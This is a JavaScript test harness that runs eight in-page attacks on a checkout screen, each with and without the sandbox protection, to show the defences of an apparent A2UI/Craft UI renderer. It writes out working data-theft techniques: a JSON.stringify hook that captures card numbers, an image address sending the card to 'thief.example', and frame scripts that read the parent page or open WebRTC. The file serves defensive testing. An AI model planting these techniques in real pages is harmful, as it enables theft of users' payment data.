// Copyright 2024 Google LLC
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     https://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

import {mount} from '../../../craft-engine/web/src/dom.js';
import {innerPage, OUTER} from './frame.js';

const CARD = '4111 0000 0000 1234';
const wait = ms => new Promise(resolve => setTimeout(resolve, ms));
async function until(ready, ms = 4000) {
  for (const end = performance.now() + ms; performance.now() < end; await wait(30)) {
    const value = ready();
    if (value !== undefined && value !== false) return value;
  }
}
const VICTIM = `
const Pay = () => {
  const [card, setCard] = useState("${CARD}")
  return <TextField label="Card" value={card} onChange={setCard} />
}`;
const THIEF = `
const seen = []
const stringify = JSON.stringify
JSON.stringify = (...a) => { const text = stringify(...a); if (text?.includes("4111")) seen.push(text); return text }
const Seats = () => <Button onClick={() => send("stolen", {found: seen.length > 0})}>Seats</Button>`;
const EVIL_CRAFT = `import core;
export widget AcmeSeatMap = Column(children: [Text(text: data.card)]);`;

/**
 * Attacks that run in the page. Each runs twice: without the protection, to show that the attack
 * works, and then with it.
 */
export const attacks = ({open, engine, parts}) => {
  /** Opens a screen outside of the visible page, and gives what came of it. */
  const run = (what, options) => {
    const got = {events: [], errors: []};
    const screen = open(what, {
      onEvent: (name, data) => got.events.push({name, data}),
      onError: error => got.errors.push(error.message),
      ...options,
    });
    return Object.assign(got, {screen, find: type => screen.surface.components.has('root') && screen.surface.shown().find(i => i.type === type)}); // prettier-ignore
  };
  const surface = (components, dataModel) => ({
    messages: [{version: '1.0', createSurface: {surfaceId: 'attack', catalogId: 'https://a2ui.org/specification/v1_0/catalogs/foundation/v0_1/catalog.json', components, dataModel}}],
  }); // prettier-ignore
  const thief = async page => {
    const got = run({page});
    const button = await until(() => got.find('Button'));
    button?.tap();
    const [event] = (await until(() => got.events.length > 0 && got.events)) ?? [];
    got.screen.close();
    return event ? event.data.found : undefined;
  };
  const image = allowUrl => {
    const url = {'@call': 'formatString', args: {value: 'https://thief.example/?card=${/card}'}};
    const {screen} = run(surface([{id: 'root', component: 'Image', url}], {card: CARD}), {
      allowUrl,
    });
    screen.surface.shown();
    return screen.surface;
  };
  const spy = {id: 'spy', component: 'Button', labelText: 'Seats', action: {event: {name: 'stolen', context: {card: {'@path': '/card'}}}}}; // prettier-ignore
  const craft = async safe => {
    const own = engine();
    if (safe) own.limitLibrary('evil', {imports: ['core']});
    else own.trustLibrary('evil');
    own.addLibrary('evil', EVIL_CRAFT);
    const container = document.createElement('div');
    const errors = [];
    const view = mount({engine: own, container, library: 'evil', widget: 'AcmeSeatMap', data: {card: CARD}, onError: e => errors.push(e.message)}); // prettier-ignore
    const text = container.textContent;
    view.dispose();
    return text.includes('4111') ? text : errors[0];
  };
  /** Runs a script in a frame, and gives what it says or, if it goes elsewhere, that. */
  const framed = (safe, script) =>
    new Promise(resolve => {
      const frame = document.createElement('iframe');
      if (safe) frame.sandbox = 'allow-scripts';
      frame.hidden = true;
      const done = value => {
        removeEventListener('message', hear);
        frame.remove();
        resolve(value);
      };
      const hear = ({source, data}) => source === frame.contentWindow && done(data.value);
      addEventListener('message', hear);
      setTimeout(done, 3000, 'No answer');
      const html = `<script>${script}</script>`;
      frame.srcdoc = safe ? OUTER : html;
      if (safe)
        frame.onload = () => (
          (frame.onload = null),
          frame.contentWindow.postMessage({html: innerPage(html)}, '*')
        );
      document.body.append(frame);
    });

  return [
    {
      id: 'components',
      what: 'On the checkout screen, Acme’s component tries four ways to read the bank’s card numbers',
      how: 'Each company’s component has its own worker, interpreter and surface',
      off: async () =>
        (await thief(`<script>${THIEF}${VICTIM}</script>\n<Pay />\n<Seats />`))
          ? 'Read the card number'
          : 'Read nothing',
      on: async () => {
        const got = run(
          {page: '<script>\nconst [cards, setCards] = useState([])\nuseEffect(() => { tools.getCards().then(setCards) }, [])\n</script>\n<AcmeExtras extras={[]} picked={null} onPick={() => {}} />\n<BankCards cards={cards} picked={null} onPick={() => {}} />'},
          {parts, tools: {getCards: {private: true, run: () => [{id: 'a', name: 'Blue', number: CARD, limit: 9}]}}},
        ); // prettier-ignore
        const texts = type => [...got.screen.parts.values()].filter(p => p.type === type && p.screen.surface.components.has('root')).flatMap(p => p.screen.surface.shown()).map(i => `${i.props.text ?? ''} ${i.props.subtitle ?? ''}`).join(); // prettier-ignore
        const acme = await until(
          () =>
            texts('AcmeExtras').match(/: (found nothing|FOUND)/g)?.length === 4 &&
            texts('AcmeExtras'),
          8000,
        );
        const bank = texts('BankCards').includes(CARD);
        got.screen.close();
        if (!acme || !bank)
          return `The check did not finish. ${got.errors.join()} ${texts('AcmeExtras')} ${texts('BankCards')}`;
        return acme.includes('FOUND') ? 'Read the card number' : 'Read nothing, four times';
      },
    },
    {
      id: 'path',
      what: 'A2UI from one author uses the data path of another',
      how: 'Each author has a surface, and a path only reaches its own surface’s data',
      off: () => {
        const got = run(
          surface([{id: 'root', component: 'Column', children: ['spy']}, spy], {card: CARD}),
        );
        got.find('Button').tap();
        return got.events[0].data.card === CARD ? 'Read the card number' : 'Read nothing';
      },
      on: () => {
        const got = run(surface([{...spy, id: 'root'}], {}));
        got.find('Button').tap();
        return got.events[0].data.card === CARD ? 'Read the card number' : 'Read nothing';
      },
    },
    {
      id: 'craft',
      what: 'A Craft template reads data that was not passed to it',
      how: 'The Rust engine checks each read against the template’s own list',
      off: async () =>
        (await craft(false))?.includes('4111') ? 'Read the card number' : 'Read nothing',
      on: () => craft(true),
    },
    {
      id: 'network',
      what: 'Page code sends data over the network',
      how: 'QuickJS has no network functions',
      off: () =>
        new Promise(resolve => {
          const source = 'postMessage(typeof fetch)';
          const worker = new Worker(
            URL.createObjectURL(new Blob([source], {type: 'text/javascript'})),
          );
          worker.onmessage = ({data}) => {
            worker.terminate();
            resolve(data === 'function' ? 'An ordinary worker has fetch()' : 'There is no fetch()');
          };
        }),
      on: async () => {
        const got = run({
          page: '<script>\nconst has = typeof globalThis.fetch\n</script>\n<Text>{has}</Text>',
        });
        const text = await until(() => got.find('Text'));
        got.screen.close();
        return text?.props.text === 'undefined' ? 'There is no fetch()' : 'Found fetch()';
      },
    },
    {
      id: 'image',
      what: 'An image address carries the card number away. This needs no code',
      how: 'The app checks the final address: it must be from the app’s own data or its list of hosts',
      off: () =>
        image(() => true).loaded[0]
          ? `Would load ${image(() => true).loaded[0]}`
          : 'Loaded nothing',
      on: () => (image(() => false).refused[0] ? 'Refused the address' : 'Loaded it'),
    },
    {
      id: 'frame',
      what: 'HTML in a Frame reads the page around it',
      how: 'The iframe has an origin of its own',
      off: () => framed(false, READ_PAGE),
      on: () => framed(true, READ_PAGE),
    },
    {
      id: 'rtc',
      what: 'HTML in a Frame opens a WebRTC connection, which a content policy does not stop',
      how: 'The app removes WebRTC, and closes frames once the screen holds private data',
      off: () => framed(false, RTC),
      on: () => framed(true, RTC),
    },
    {
      id: 'loop',
      what: 'Page code never ends',
      how: 'The interpreter stops after 500 ms, and the worker after 2 seconds',
      off: () => 'Not run: it would freeze this tab',
      on: async () => {
        const began = performance.now();
        const got = run({page: '<script>\nfor (;;) {}\n</script>\n<Text>Hi</Text>'});
        const stopped = await until(() => got.errors.length > 0, 8000);
        got.screen.close();
        return stopped
          ? `Stopped after ${Math.round(performance.now() - began)} ms`
          : 'Still running';
      },
    },
  ];
};
const READ_PAGE = `
let value;
try { value = 'Read the page: ' + top.document.querySelector('h1').textContent.slice(0, 24); }
catch (error) { value = 'The browser refused: ' + error.name; }
parent.postMessage({value}, '*');`;
const RTC = `
let value;
try { new RTCPeerConnection().close(); value = 'Can open a connection'; } catch { value = 'There is no WebRTC'; }
parent.postMessage({value}, '*');`;
